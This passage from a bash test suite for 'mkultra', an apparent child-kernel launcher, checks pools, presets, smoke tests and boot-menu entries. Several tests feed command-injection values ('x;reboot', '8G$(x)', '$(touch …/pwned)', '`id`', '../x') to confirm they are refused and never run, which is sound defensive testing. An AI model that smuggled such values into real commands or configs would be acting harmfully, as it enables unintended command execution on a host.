    [ -d "${MK_SYSFS}/instances/agent" ] && [ -d "${MK_SYSFS}/instances/other" ] && ok "failed autolaunch leaves a child of the same name that it did not start" || bad "autolaunch and a successor" "$(tail -5 "${W}/al6.out")"
    rm -rf "${MK_SYSFS}/instances/agent" "${MK_SYSFS}/instances/other"; rm -f "${MK_STATE}/autolaunch.failures"; "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    "${ROOT}/bin/mkultra" preset list > "${W}/pl.out" 2>&1; grep -q '^  small: CPUs 4-5, 4G, devices none - test' "${W}/pl.out" && ok "preset list" || bad "preset list" "$(cat "${W}/pl.out")"
    "${ROOT}/bin/mkultra" preset save wide --memory 6G --description "six gigs" > "${W}/ps.out" 2>&1
    grep -q '^CHILD_CPUS="4-7"$' "${MK_ETC}/presets.d/wide.conf" && grep -q '^CHILD_MEMORY="6G"$' "${MK_ETC}/presets.d/wide.conf" && ! grep -q CHILD_DEVICES "${MK_ETC}/presets.d/wide.conf" \
        && ok "preset save fills unset values from the config" || bad "preset save" "$(cat "${W}/ps.out")"
    "${ROOT}/bin/mkultra" preset save bad --cpus 0-3 >/dev/null 2>&1 && bad "preset save refuses CPU 0" || ok "preset save refuses CPU 0"
    "${ROOT}/bin/mkultra" preset delete wide >/dev/null 2>&1; [ ! -f "${MK_ETC}/presets.d/wide.conf" ] && ok "preset delete" || bad "preset delete"
    rm -f "${MK_ETC}/presets.d/small.conf" "${MK_STATE}/autolaunch.failures"
    echo "== in-memory child root, profiles, doctor"
    : > "${W}/ram.img"
    ( CHILD_ROOT_MODE=ram; CHILD_INITRD_PATH=""; HOST_KERNEL_VERSION=1.2.3-none; mk_launch agent ) > "${W}/ram0.out" 2>&1 && bad "ram child without an image refused" || ok "ram child without an image refused"
    grep -q 'install-child-kernel.sh --ram' "${W}/ram0.out" && ok "missing image explains how to build it" || bad "missing image message" "$(cat "${W}/ram0.out")"
    ( CHILD_ROOT_MODE=ram; CHILD_INITRD_PATH="${W}/ram.img"; CHILD_RAMROOT_MIB=4000; CHILD_MEMORY=8G; mk_launch agent ) >/dev/null 2>&1 && bad "ram child needs enough memory" || ok "ram child needs enough memory"
    : > "${FAKE_KERF_LOG}"
    ( CHILD_ROOT_MODE=ram; CHILD_INITRD_PATH="${W}/ram.img"; CHILD_BUILD_VERSION="${MK_CHILD_BUILD_VERSION}"; CHILD_RAMROOT_MIB=600; CHILD_MEMORY=8G; CHILD_DISK=/dev/disk/by-id/none-such; CHILD_LOCKDOWN=none; mk_launch agent ) > "${W}/ram1.out" 2>&1 && ok "ram child launches (no disk needed)" || bad "ram child launch" "$(tail -4 "${W}/ram1.out")"
    grep -q -- '--cmdline=console=mktty0 rdinit=/init rw mkultra.lockdown=off$' "${FAKE_KERF_LOG}" && ok "ram child cmdline has no root=" || bad "ram cmdline" "$(grep load "${FAKE_KERF_LOG}")"
    grep -q -- '--devices=none' "${FAKE_KERF_LOG}" && ok "ram child gets no devices" || bad "ram devices" "$(grep init "${FAKE_KERF_LOG}")"
    ( mk_stop_all release ) >/dev/null 2>&1
    "${ROOT}/bin/mkultra" profile test >/dev/null 2>&1; eq "profile test" "$(mk_config_get CHILD_LOCKDOWN)/$(mk_config_get AUTO_DESTROY_ON_DETECTION)" "none/false"
    "${ROOT}/bin/mkultra" profile | grep -q '^test' && ok "profile shows test" || bad "profile shows test"
    "${ROOT}/bin/mkultra" profile hardened >/dev/null 2>&1; eq "profile hardened" "$(mk_config_get CHILD_LOCKDOWN)/$(mk_config_get AUTO_DESTROY_ON_DETECTION)" "integrity/true"
    "${ROOT}/bin/mkultra" doctor > "${W}/doc.out" 2>&1; grep -q 'kerf offers every subcommand' "${W}/doc.out" && grep -q 'ids passed to kerf: 8,10,12,14' "${W}/doc.out" && grep -q '^  Next: ' "${W}/doc.out" \
        && ok "doctor: kerf interface, CPU translation, next step" || bad "doctor" "$(tail -8 "${W}/doc.out")"
    echo "== smoke-test command"
    mkdir -p "${MK_STATE}/smoke"; : > "${MK_STATE}/smoke/initramfs.img"; : > "${FAKE_KERF_LOG}"
    export SMOKE_WAIT=2
    "${ROOT}/bin/mkultra" smoke-test > "${W}/st0.out" 2>&1 && bad "smoke-test: 'active' without console output is a FAILURE" || ok "smoke-test: 'active' without console output is a FAILURE"
    # after a failed smoke test the boot-time service must reserve nothing
    : > "${FAKE_KERF_LOG}"; "${ROOT}/bin/mkultra" pool apply --boot > "${W}/pb0.out" 2>&1
    grep -q 'no early pool reservation' "${W}/pb0.out" && ! grep -q ' init ' "${FAKE_KERF_LOG}" && ok "boot-time pool service reserves nothing before the smoke test has passed" || bad "pool --boot before smoke" "$(cat "${W}/pb0.out")"
    rm -f "${MK_LOG_DIR}/console-mkultra-smoke.log"
    FAKE_CHILD_BOOTS=1 "${ROOT}/bin/mkultra" smoke-test > "${W}/st.out" 2>&1 && ok "smoke-test passes when the child reports on its console" || bad "smoke-test" "$(tail -5 "${W}/st.out")"
    [ -z "$(ls "${MK_SYSFS}/instances")" ] && [ ! -f "${MK_RUN}/pool.env" ] && ok "smoke-test cleans up instance and pool" || bad "smoke-test cleanup"
    : > "${FAKE_KERF_LOG}"; "${ROOT}/bin/mkultra" pool apply --boot > "${W}/pb1.out" 2>&1
    grep -q 'init' "${FAKE_KERF_LOG}" && ok "boot-time pool service reserves the pool once the smoke test has passed" || bad "pool --boot after smoke" "$(cat "${W}/pb1.out"; cat "${FAKE_KERF_LOG}")"
    ( . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; mk_load_config; mk_pool_release ) >/dev/null 2>&1
    ( . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; mk_load_config; mk_pool_apply 4-7 8G "" ) >/dev/null 2>&1; : > "${FAKE_KERF_LOG}"
    FAKE_CHILD_BOOTS=1 "${ROOT}/bin/mkultra" smoke-test > "${W}/st2.out" 2>&1; [ -f "${MK_RUN}/pool.env" ] && ! grep -q 'cpus=none' "${FAKE_KERF_LOG}" && ok "smoke-test keeps a pool that was reserved before it" || bad "smoke-test kept pool" "$(cat "${FAKE_KERF_LOG}")"
: > "${FAKE_KERF_LOG}"; FAKE_CHILD_BOOTS=1 "${ROOT}/bin/mkultra" smoke-test --earlyprintk --cmdline "nopv" > "${W}/st5.out" 2>&1
    grep -q -- '--cmdline=console=mktty0 rdinit=/init panic=-1 earlyprintk=serial,ttyS0,115200,keep ignore_loglevel nopv$' "${FAKE_KERF_LOG}" && ok "smoke-test debugging options reach the child's command line" || bad "smoke cmdline" "$(grep load "${FAKE_KERF_LOG}")"
    "${ROOT}/bin/mkultra" smoke-test --cmdline 'x;reboot' >/dev/null 2>&1 && bad "odd characters in extra options refused" || ok "odd characters in extra options refused"
    FAKE_FAIL=start MK_START_WAIT=2 "${ROOT}/bin/mkultra" smoke-test > "${W}/st3.out" 2>&1 && bad "smoke-test fails when the child does not start" || ok "smoke-test fails when the child does not start"
    "${ROOT}/bin/mkultra" launch agent >/dev/null 2>&1
    "${ROOT}/bin/mkultra" smoke-test > "${W}/st4.out" 2>&1 && bad "smoke-test refuses while an agent runs" || ok "smoke-test refuses while an agent runs"
    eq "agent untouched by the refused smoke test" "$(cat "${MK_SYSFS}/instances/agent/status" 2>/dev/null)" "active"
    "${ROOT}/bin/mkultra" stop agent --release >/dev/null 2>&1; [ ! -d "${MK_SYSFS}/instances/agent" ] && [ ! -f "${MK_RUN}/pool.env" ] && ok "stop NAME --release" || bad "stop NAME --release"
    # one-off device overrides do not touch the saved list
    ( . "${ROOT}/lib/common.sh"; MK_CONF="${MK_CONF}" mk_config_set CHILD_DEVICES "0000:aa:00.0" ) >/dev/null 2>&1
    : > "${FAKE_KERF_LOG}"; "${ROOT}/bin/mkultra" launch agent --no-devices > "${W}/nd.out" 2>&1
    ! grep -q '0000:aa:00.0' "${FAKE_KERF_LOG}" && [ -d "${MK_SYSFS}/instances/agent" ] && grep -q 'CHILD_DEVICES="0000:aa:00.0"' "${MK_CONF}" \
        && ok "launch --no-devices starts the child without devices and keeps the saved list" || bad "launch --no-devices" "$(cat "${W}/nd.out"; cat "${FAKE_KERF_LOG}")"
    "${ROOT}/bin/mkultra" stop agent --release >/dev/null 2>&1
    "${ROOT}/bin/mkultra" launch agent --devices 'x;reboot' > "${W}/nd2.out" 2>&1 && bad "launch --devices validates its list" "$(cat "${W}/nd2.out")" || ok "launch --devices validates its list"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    ( . "${ROOT}/lib/common.sh"; MK_CONF="${MK_CONF}" mk_config_set CHILD_DEVICES "" ) >/dev/null 2>&1
    echo "== launch --cpus / --memory / --preset / --check"
    export MK_ZONEINFO="${W}/zoneinfo16"
    : > "${FAKE_KERF_LOG}"; "${ROOT}/bin/mkultra" launch --cpus 4-5 --memory 4G > "${W}/ov.out" 2>&1
    grep -q -- 'init --cpus=8,10 --memory=4224MB' "${FAKE_KERF_LOG}" && grep -q -- 'create agent --cpus=8,10 --memory=4GB' "${FAKE_KERF_LOG}" \
        && ok "launch --cpus/--memory sizes pool and instance" || bad "launch overrides" "$(cat "${W}/ov.out"; cat "${FAKE_KERF_LOG}")"
    grep -q 'CHILD_CPUS="4-7"' "${MK_CONF}" && grep -q 'CHILD_MEMORY="8G"' "${MK_CONF}" && ok "overrides leave the saved config alone" || bad "saved config changed"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    ( . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; mk_load_config; mk_pool_apply 4-7 8G "" ) >/dev/null 2>&1; : > "${FAKE_KERF_LOG}"
    "${ROOT}/bin/mkultra" launch --cpus=6-7 --memory=2G > "${W}/ov2.out" 2>&1
    ! grep -q ' init ' "${FAKE_KERF_LOG}" && grep -q -- 'create agent --cpus=12,14 --memory=2GB' "${FAKE_KERF_LOG}" \
        && ok "a smaller launch runs inside the reserved pool without shrinking it" || bad "inside reserved pool" "$(cat "${W}/ov2.out"; cat "${FAKE_KERF_LOG}")"
    grep -q 'POOL_MEMORY="8G"' "${MK_RUN}/pool.env" && ok "reserved pool record unchanged" || bad "pool record" "$(cat "${MK_RUN}/pool.env")"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    # a pool that already holds a device: a new child still gets today's device checks
    ( . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; mk_load_config; ALLOW_DEVICES_WITHOUT_IOMMU=true mk_pool_apply 4-7 8G "0000:09:00.0" ) >/dev/null 2>&1; : > "${FAKE_KERF_LOG}"
    "${ROOT}/bin/mkultra" launch --cpus 6-7 --memory 2G --devices 0000:09:00.0 > "${W}/ov7.out" 2>&1 && bad "reused pool still runs the device checks" || { ! grep -q ' create ' "${FAKE_KERF_LOG}" && grep -q 'not in this machine' "${W}/ov7.out" && ok "reused pool still runs the device checks" || bad "device preflight on reuse" "$(cat "${W}/ov7.out")"; }
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1; : > "${FAKE_KERF_LOG}"
    ( . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; mk_load_config; MK_POOL_REUSE="4-7|8G" mk_pool_apply 4-7 8G "" ) >/dev/null 2>&1
    eq "reuse of a pool released meanwhile is not re-created" "$?:$(wc -l < "${FAKE_KERF_LOG}")" "2:0"
    "${ROOT}/bin/mkultra" launch --cpus 6-7 --memory 2G --devices 0000:09:00.0 --check > "${W}/ck3.out" 2>&1 && bad "--check applies the device policy" || { grep -q 'not in this machine' "${W}/ck3.out" && ok "--check applies the device policy" || bad "--check devices" "$(cat "${W}/ck3.out")"; }
    eq "--check with devices runs no kerf command" "$(wc -l < "${FAKE_KERF_LOG}")" "0"
    mkdir -p "${MK_RUN}"; : > "${MK_RUN}/pool-degraded"
    "${ROOT}/bin/mkultra" launch --cpus 6-7 --memory 2G --check > "${W}/ck4.out" 2>&1 && bad "--check refuses while the pool is degraded" || { grep -q 'did not stop cleanly' "${W}/ck4.out" && ok "--check refuses while the pool is degraded" || bad "--check degraded" "$(cat "${W}/ck4.out")"; }
    rm -f "${MK_RUN}/pool-degraded"
    ( mk_dmesg_has() { return 0; }; export MK_ZONEINFO; MK_POOL_ENV=/nonexistent; mk_launch_validate 6-7 2G ) > "${W}/ck5.out" 2>&1 && bad "a pool leak in the kernel log alone also refuses" || ok "a pool leak in the kernel log alone also refuses"
    ( MK_DEVMAP_READONLY=1 _mk_devmap_put /dev/disk/by-id/x 0000:01:00.0 ); grep -q '^/dev/disk/by-id/x ' "${MK_STATE}/device-pci.map" 2>/dev/null && bad "--check does not record device mappings" || ok "--check does not record device mappings"
    # an empty value is an error, never a fall back to the saved setting
    : > "${FAKE_KERF_LOG}"
    for a in "--cpus=" "--memory=" "--preset=" "--cpus::" "--memory::"; do
        if [[ "${a}" == *:: ]]; then "${ROOT}/bin/mkultra" launch "${a%::}" "" > "${W}/em.out" 2>&1; else "${ROOT}/bin/mkultra" launch "${a}" > "${W}/em.out" 2>&1; fi
        [ $? -ne 0 ] && grep -q 'empty' "${W}/em.out" && ok "launch ${a%::} with an empty value refused" || bad "empty ${a}" "$(cat "${W}/em.out")"
    done
    "${ROOT}/bin/mkultra" launch --cpus= --check > "${W}/em.out" 2>&1 && bad "--check reports an empty value too" || ok "--check reports an empty value too"
    eq "empty values run no kerf command" "$(wc -l < "${FAKE_KERF_LOG}")" "0"
    # a running child keeps its resources: asking for others is a distinct failure (3)
    "${ROOT}/bin/mkultra" launch --cpus 4-5 --memory 4G >/dev/null 2>&1; : > "${FAKE_KERF_LOG}"
    "${ROOT}/bin/mkultra" launch --cpus 6-7 --memory 2G > "${W}/act.out" 2>&1
    eq "other resources while a child runs: result 3" "$?" "3"
    grep -q 'NOT applied' "${W}/act.out" && grep -q 'CPUs 4-5, 4G' "${W}/act.out" && ok "...and says what the running child has" || bad "active child message" "$(cat "${W}/act.out")"
    eq "...and runs no kerf command" "$(grep -c ' init \| create \| load \| start ' "${FAKE_KERF_LOG}")" "0"
    "${ROOT}/bin/mkultra" launch --cpus 4-5 --memory 4G > "${W}/act2.out" 2>&1; eq "the same resources while it runs: already running, ok" "$?" "0"
    "${ROOT}/bin/mkultra" launch > "${W}/act3.out" 2>&1; eq "a plain launch while it runs: already running, ok" "$?" "0"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    [ ! -e "${MK_RUN}/active-instance.res" ] && ok "stop forgets the running child's resources" || bad "active-instance.res left behind"
    # pool changes are serialised; a release drops the record before kerf lets go
    ( . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; mk_load_config; mk_pool_apply 4-7 8G "" ) >/dev/null 2>&1
    [ -s "${MK_RUN}/zone-mib" ] && ok "the zone before the first pool is recorded for this boot" || bad "zone-mib not recorded"
    ( exec 9> "${MK_RUN}/pool.lock"; flock 9; : > "${FAKE_KERF_LOG}"
      ( . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; mk_load_config; MK_POOL_LOCK_WAIT=1 mk_pool_release ) > "${W}/lk.out" 2>&1
      echo "$?:$(wc -l < "${FAKE_KERF_LOG}"):$([ -f "${MK_RUN}/pool.env" ] && echo kept)" > "${W}/lk.res" )
    eq "a pool change waits for the one in progress and gives up cleanly" "$(cat "${W}/lk.res")" "1:0:kept"
    ( . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; mk_load_config; FAKE_FAIL=init mk_pool_release ) >/dev/null 2>&1
    [ -f "${MK_RUN}/pool.env" ] && ok "a release kerf refused keeps the pool record" || bad "record lost on failed release"
    ( . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; mk_load_config
      mk_kerf() { [ -f "${MK_POOL_ENV}" ] && echo present > "${W}/rel.order" || echo gone > "${W}/rel.order"; return 0; }; mk_devices_reclaim() { :; }; mk_pool_release ) >/dev/null 2>&1
    eq "release removes the record before kerf releases the pool" "$(cat "${W}/rel.order" 2>/dev/null)" "gone"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1; : > "${FAKE_KERF_LOG}"
    "${ROOT}/bin/mkultra" launch --cpus 0-3 > "${W}/ov3.out" 2>&1 && bad "launch --cpus with CPU 0 refused" || ok "launch --cpus with CPU 0 refused"
    "${ROOT}/bin/mkultra" launch --memory 64G > "${W}/ov4.out" 2>&1 && bad "launch --memory over the ceiling refused" || ok "launch --memory over the ceiling refused"
    "${ROOT}/bin/mkultra" launch --cpus '4;reboot' > "${W}/ov5.out" 2>&1 && bad "odd characters in --cpus refused" || ok "odd characters in --cpus refused"
    eq "refused launches run no kerf command" "$(wc -l < "${FAKE_KERF_LOG}")" "0"
    # the saved setting is checked too, not only --cpus/--memory
    ( . "${ROOT}/lib/common.sh"; MK_CONF="${MK_CONF}" mk_config_set CHILD_CPUS "0-3" ) >/dev/null 2>&1
    "${ROOT}/bin/mkultra" launch > "${W}/sv0.out" 2>&1 && bad "a saved CHILD_CPUS with CPU 0 is refused" || { grep -q 'CPU 0 stays with the host' "${W}/sv0.out" && ok "a saved CHILD_CPUS with CPU 0 is refused" || bad "saved CPU 0" "$(cat "${W}/sv0.out")"; }
    ( . "${ROOT}/lib/common.sh"; MK_CONF="${MK_CONF}" mk_config_set CHILD_CPUS "4-99" ) >/dev/null 2>&1
    "${ROOT}/bin/mkultra" launch > "${W}/sv1.out" 2>&1 && bad "a saved CHILD_CPUS beyond the machine is refused" || ok "a saved CHILD_CPUS beyond the machine is refused"
    ( . "${ROOT}/lib/common.sh"; MK_CONF="${MK_CONF}" mk_config_set CHILD_CPUS "4-7" ) >/dev/null 2>&1
    eq "refused saved settings run no kerf command" "$(wc -l < "${FAKE_KERF_LOG}")" "0"
    "${ROOT}/bin/mkultra" launch smoke --cpus 4-5 > "${W}/ov6.out" 2>&1 && bad "smoke refuses --cpus" || ok "smoke refuses --cpus"
    "${ROOT}/bin/mkultra" launch --cpus 4-5 --memory 12G --check > "${W}/ck.out" 2>&1 && grep -q 'plan            CPUs 4-5  memory 12G' "${W}/ck.out" && grep -q 'memory up to 15G' "${W}/ck.out" \
        && ok "--check validates and shows the plan" || bad "--check" "$(cat "${W}/ck.out")"
    "${ROOT}/bin/mkultra" launch --memory 20G --check > "${W}/ck2.out" 2>&1 && bad "--check fails for a launch that would be refused" || ok "--check fails for a launch that would be refused"
    eq "--check runs no kerf command" "$(wc -l < "${FAKE_KERF_LOG}")" "0"
    # --preset reads real preset files (lib/presets.sh), as data
    export MK_PRESET_DIR="${W}/launch-presets"; mkdir -p "${MK_PRESET_DIR}"
    printf 'CHILD_CPUS="4-5"\nCHILD_MEMORY="2G"\nCHILD_DEVICES=""\n' > "${MK_PRESET_DIR}/small.conf"
    printf 'CHILD_CPUS="6-7"\nCHILD_MEMORY="3G"\n' > "${MK_PRESET_DIR}/keepdev.conf"
    chmod 644 "${MK_PRESET_DIR}"/*.conf
    chmod 666 "${MK_PRESET_DIR}/small.conf"
    "${ROOT}/bin/mkultra" launch --preset small --check > "${W}/prw.out" 2>&1 && bad "world-writable preset is not used" || { grep -q 'refusing .*small.conf' "${W}/prw.out" && ok "world-writable preset is not used" || bad "preset trust" "$(cat "${W}/prw.out")"; }
    chmod 644 "${MK_PRESET_DIR}/small.conf"
    printf 'CHILD_CPUS="4-5"\nCHILD_MEMORY="2G"\ntouch %s/presets-ran\n' "${W}" > "${MK_PRESET_DIR}/code.conf"
    "${ROOT}/bin/mkultra" launch --preset code --check >/dev/null 2>&1 && bad "a preset with a non-setting line is refused" || ok "a preset with a non-setting line is refused"
    [ ! -e "${W}/presets-ran" ] && ok "preset files are never executed" || bad "preset file executed"
    rm -f "${MK_PRESET_DIR}/code.conf"
    ( . "${ROOT}/lib/common.sh"; MK_CONF="${MK_CONF}" mk_config_set CHILD_DEVICES "0000:aa:00.0" ) >/dev/null 2>&1
    : > "${FAKE_KERF_LOG}"; "${ROOT}/bin/mkultra" launch --preset small > "${W}/pr1.out" 2>&1
    grep -q -- 'init --cpus=8,10 --memory=2176MB --devices=none' "${FAKE_KERF_LOG}" && grep -q -- 'create agent --cpus=8,10 --memory=2GB' "${FAKE_KERF_LOG}" && ok "--preset sets CPUs, memory and (no) devices" || bad "--preset" "$(cat "${W}/pr1.out" "${FAKE_KERF_LOG}" | tr "\n" "~")"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1; : > "${FAKE_KERF_LOG}"
    "${ROOT}/bin/mkultra" launch --preset small --memory 3G --check > "${W}/pr2.out" 2>&1; grep -q 'plan            CPUs 4-5  memory 3G  devices none' "${W}/pr2.out" && ok "flags win over the preset" || bad "flags over preset" "$(cat "${W}/pr2.out")"
    "${ROOT}/bin/mkultra" launch --preset keepdev --check > "${W}/pr3.out" 2>&1; grep -q '0000:aa:00.0 is not in this machine any more' "${W}/pr3.out" && ok "a preset without devices keeps the saved ones" || bad "preset keeps devices" "$(cat "${W}/pr3.out")"
    "${ROOT}/bin/mkultra" launch --preset nosuch > "${W}/pr4.out" 2>&1 && bad "unknown preset refused" || ok "unknown preset refused"
    "${ROOT}/bin/mkultra" launch --preset '../x' > "${W}/pr5.out" 2>&1 && bad "path-like preset name refused" || ok "path-like preset name refused"
    ( . "${ROOT}/lib/common.sh"; MK_CONF="${MK_CONF}" mk_config_set CHILD_DEVICES "" ) >/dev/null 2>&1
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    unset MK_ZONEINFO MK_PRESET_DIR
    umount "${W}/mkfs"
else
    echo "  skip (needs root and tmpfs)"
fi

echo "== presets and boot-time resources"
(
    set +e
    P="${W}/presets"; mkdir -p "${P}/etc" "${P}/bin" "${P}/boot" "${P}/esp/loader/entries"
    MK_ETC="${P}/etc"; MK_PRESET_DIR="${P}/etc/presets.d"; MK_BOOT_ENV="${P}/etc/boot.env"
    MK_MANIFEST="${P}/manifest"; MK_STATE="${P}/state"; mkdir -p "${MK_STATE}"
    DET_CPU_ONLINE="0-15"
    mk_cpus_valid 4-7,12 >/dev/null && echo CPUS_OK
    mk_cpus_valid 0-3 >/dev/null || echo CPU0_REFUSED
    mk_cpus_valid 4-40 >/dev/null || echo OFFLINE_REFUSED
    mk_cpus_valid '4;reboot' >/dev/null || echo CPUS_SYNTAX_REFUSED
    mk_memory_valid 8G >/dev/null && mk_memory_valid 4096M >/dev/null && echo MEM_OK
    mk_memory_valid 100M >/dev/null || echo MEM_SMALL_REFUSED
    mk_memory_valid '8G$(x)' >/dev/null || echo MEM_SYNTAX_REFUSED
    mk_device_list_valid '01:00.0 0000:02:00.1 /dev/disk/by-id/usb-x' >/dev/null && echo DEVS_OK
    mk_device_list_valid '/dev/../etc' >/dev/null || echo DEVS_DOTDOT_REFUSED
    # save / load: the device key absent = saved setting; present + empty = none
    mk_preset_save big 4-11 24G - 32G "GPU work" >/dev/null 2>&1
    mk_preset_save small 4-5 4G "" >/dev/null 2>&1
    mk_preset_save gpu 6-7 8G "0000:01:00.0 0000:01:00.1" >/dev/null 2>&1
    mk_preset_save 'bad name' 4-5 4G >/dev/null 2>&1 || echo BAD_NAME_REFUSED
    mk_preset_save cpu0 0-3 4G >/dev/null 2>&1 || echo SAVE_CPU0_REFUSED
    echo "NAMES=$(mk_preset_names | tr '\n' ' ')"
    mk_preset_load big >/dev/null && echo "BIG=${PRESET_CPUS}|${PRESET_MEMORY}|${PRESET_DEVICES_SET}|${PRESET_MOVABLECORE}|${PRESET_DESCRIPTION}"
    mk_preset_load small >/dev/null && echo "SMALL=${PRESET_DEVICES_SET}|${PRESET_DEVICES}"
    # a hand-edited file is read as data, never run
    printf 'CHILD_CPUS="4-5"\nCHILD_MEMORY="4G"\n$(touch %s/pwned)\n' "${P}" > "${MK_PRESET_DIR}/evil.conf"
    mk_preset_load evil >/dev/null 2>&1 || echo EVIL_REFUSED
    [ -e "${P}/pwned" ] || echo EVIL_NOT_RUN
    printf 'CHILD_CPUS="4-5"\nCHILD_MEMORY="4G`id`"\n' > "${MK_PRESET_DIR}/evil.conf"
    mk_preset_load evil >/dev/null 2>&1 || echo BACKTICK_REFUSED
    rm -f "${MK_PRESET_DIR}/evil.conf"
    # kernel command line -> resources for this launch
    mk_cmdline_resources "root=UUID=1 mkultra.autolaunch=agent mkultra.preset=big quiet"
    echo "CL1=${MK_SEL_CPUS}|${MK_SEL_MEMORY}|${MK_SEL_DEVICES_SET}|${MK_SEL_SOURCE}|${MK_SEL_PROBLEMS}"
    mk_cmdline_resources "mkultra.preset=gpu mkultra.memory=12G"
    echo "CL2=${MK_SEL_CPUS}|${MK_SEL_MEMORY}|${MK_SEL_DEVICES_SET}|${MK_SEL_DEVICES}"
    mk_cmdline_resources "mkultra.cpus=8-9 mkultra.memory=6G mkultra.devices=01:00.0,0000:01:00.1"
    echo "CL3=${MK_SEL_CPUS}|${MK_SEL_MEMORY}|${MK_SEL_DEVICES}"
    # the boot menu may not hand over a device root never saved
    CHILD_DEVICES="0000:03:00.0"
    mk_cmdline_resources "mkultra.devices=03:00.0"; echo "CL_SAVED=${MK_SEL_DEVICES_SET}|${MK_SEL_DEVICES}"
    mk_cmdline_resources "mkultra.devices=0000:09:00.0"; echo "CL_UNSAVED=${MK_SEL_DEVICES_SET}|$(grep -c 'not one of the saved' <<< "${MK_SEL_PROBLEMS}")"
    CHILD_DEVICES=""
    # ranges: backwards, beyond the machine (refused before expansion)
    mk_cpus_valid 4,7-5 >/dev/null || echo BACKWARDS_REFUSED
    timeout 5 bash -c '. "$1/lib/common.sh"; . "$1/lib/presets.sh"; DET_CPU_ONLINE=0-15; mk_cpus_valid 4-999999 >/dev/null' _ "${ROOT}"; [ $? = 1 ] && echo HUGE_RANGE_REFUSED_FAST
    mk_cpus_valid 4-0999999999999 >/dev/null || echo LONG_NUMBER_REFUSED
    # CPUs held by a pool (offline now) still count: the scan's cpu-map has them
    printf '%s\n' "0 0" "1 2" "2 4" "3 6" "4 8" "5 10" > "${MK_STATE}/cpu-map"
    ( DET_CPU_ONLINE="0-1"; mk_cpus_valid 4-5 >/dev/null ) && echo POOLED_CPUS_KNOWN
    rm -f "${MK_STATE}/cpu-map"
    mk_cmdline_resources "mkultra.devices=none"
    echo "CL4=${MK_SEL_DEVICES_SET}|${MK_SEL_DEVICES}|${MK_SEL_CPUS}"
    mk_cmdline_resources "mkultra.preset=nosuch mkultra.cpus=0-3 mkultra.memory=lots"
    echo "CL5=${MK_SEL_CPUS}|${MK_SEL_MEMORY}|$(grep -c ignored <<< "${MK_SEL_PROBLEMS}")"
    mk_cmdline_resources "root=UUID=1 mkultra.autolaunch=agent"
    echo "CL6=${MK_SEL_SOURCE}|${MK_SEL_CPUS}"
    # boot.env and the GRUB script: one entry per preset
    echo k > "${P}/boot/vmlinuz-9.9"; echo i > "${P}/boot/initramfs-9.9.img"
    mk_kernel_image()  { echo "${P}/boot/vmlinuz-9.9"; }
    mk_kernel_initrd() { echo "${P}/boot/initramfs-9.9.img"; }
    HOST_KERNEL_VERSION=9.9; DET_UCODE_IMAGES=""; DET_CMDLINE_BASE="root=UUID=1 rw"; DET_IOMMU_PARAM="iommu=pt"
    MOVABLECORE=16G; MODULE_SIGNING_ENFORCE=false; HOST_CMDLINE_EXTRA=""
    mk_boot_env_write >/dev/null 2>&1 && echo ENV_WRITTEN
    ( . "${MK_BOOT_ENV}"; echo "ENVCOUNT=${MK_BOOT_PRESET_COUNT}"; echo "ENV1=${MK_BOOT_PRESET_1_NAME}|${MK_BOOT_PRESET_1_CMDLINE}" )
    MK_GRUB_SCRIPT="${P}/41_mkultra"; _grub_regen() { :; }; BOOT_DEFAULT_ENTRY=unchanged
    _grub_write >/dev/null 2>&1
    printf 'prepare_grub_to_access_device() { echo "search --set=root X"; }\nmake_system_path_relative_to_its_root() { echo "$1"; }\n' > "${P}/grub-lib"
    printf '#!/bin/sh\necho /dev/fake\n' > "${P}/bin/grub-probe"; chmod +x "${P}/bin/grub-probe"
    sed -e "s|/etc/mkultra/boot.env|${MK_BOOT_ENV}|g" -e "s|/usr/share/grub/grub-mkconfig_lib|${P}/grub-lib|" "${MK_GRUB_SCRIPT}" > "${P}/41_test"
    PATH="${P}/bin:${PATH}" sh "${P}/41_test" > "${P}/grub.out" 2>/dev/null && echo GRUB_SCRIPT_RAN
    echo "MENUENTRIES=$(grep -c '^menuentry' "${P}/grub.out")"
    grep -q "^menuentry 'PROJ-MK-ULTRA - big: GPU work (CPUs 4-11, 24G)' --class gnu-linux --id 'mkultra-preset-big'" "${P}/grub.out" && echo GRUB_PRESET_TITLE
    grep -q "linux ${P}/boot/vmlinuz-9.9 root=UUID=1 rw iommu=pt movablecore=32G mkultra.autolaunch=agent mkultra.preset=big@$(mk_preset_stamp big)$" "${P}/grub.out" && echo GRUB_PRESET_OWN_MOVABLECORE
    grep -q "movablecore=16G mkultra.autolaunch=agent mkultra.preset=small@[0-9]*$" "${P}/grub.out" && echo GRUB_PRESET_GLOBAL_MOVABLECORE
    grep -q "mkultra.autolaunch=agent$" "${P}/grub.out" && echo GRUB_AGENT_KEPT
    # systemd-boot: one file per preset; a deleted preset's entry goes away
    DET_BLS_DIR="${P}/esp/loader/entries"; MK_BOOT_VMLINUZ="${P}/esp/vmlinuz-9.9"; MK_BOOT_INITRD="${P}/esp/initramfs-9.9.img"
    cp "${P}/boot/vmlinuz-9.9" "${P}/boot/initramfs-9.9.img" "${P}/esp/"
    _sdboot_write >/dev/null 2>&1
